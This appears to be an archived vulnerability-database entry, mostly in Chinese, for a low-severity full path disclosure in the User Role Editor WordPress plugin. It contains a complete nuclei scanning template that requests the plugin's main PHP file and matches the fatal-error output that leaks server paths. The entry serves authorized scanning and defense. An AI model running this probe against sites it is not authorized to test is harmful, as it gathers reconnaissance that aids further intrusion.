---
title: 'wp-user-role-editor-fpd: User Role Editor - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: User Role Editor
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-user-role-editor-fpd.yaml
biupoc_url: https://poc.biu.life/ti/yxNGKqCFsM1QJAdr4SatM_-b4pi2yZrIQzJ1vyf5K54hXB0vz8zs4K_QTeeisvNCyte5jNZ12SdxOmb8upTsbM-7FjxBkyJyyTcfDLSzM5i24w
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-user-role-editor-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20631174176
- https://s4e.io/tools/user-role-editor-full-path-disclosure-4395
- https://s4e.io/tools/user-role-editor-full-path-disclosure-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/db313702c721786ddcfa5874b593a7ba5b490651
---

# wp-user-role-editor-fpd: User Role Editor - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yxNGKqCFsM1QJAdr4SatM_-b4pi2yZrIQzJ1vyf5K54hXB0vz8zs4K_QTeeisvNCyte5jNZ12SdxOmb8upTsbM-7FjxBkyJyyTcfDLSzM5i24w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：User Role Editor
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

User Role Editor WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-user-role-editor-fpd

info:
  name: User Role Editor - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    User Role Editor WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/user-role-editor/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/user-role-editor/"
  tags: debug,wordpress,wp,wp-plugin,user-role-editor,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/user-role-editor/user-role-editor.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "user-role-editor")'
        condition: and
# digest: 4a0a004730450221008a0bc374db8a0910f4178294c6ad301f7e5f9af9a8a30e08cf1d397756d755df02206641cca236145964e53296a5d62ed1e1275f5ff3bde51cbf5fda794ecd5ae085:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-user-role-editor-fpd-user-role-editor-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-user-role-editor-fpd-user-role-editor-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-user-role-editor-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-user-role-editor-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20631174176
- https://s4e.io/tools/user-role-editor-full-path-disclosure-4395
- https://s4e.io/tools/user-role-editor-full-path-disclosure-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/db313702c721786ddcfa5874b593a7ba5b490651
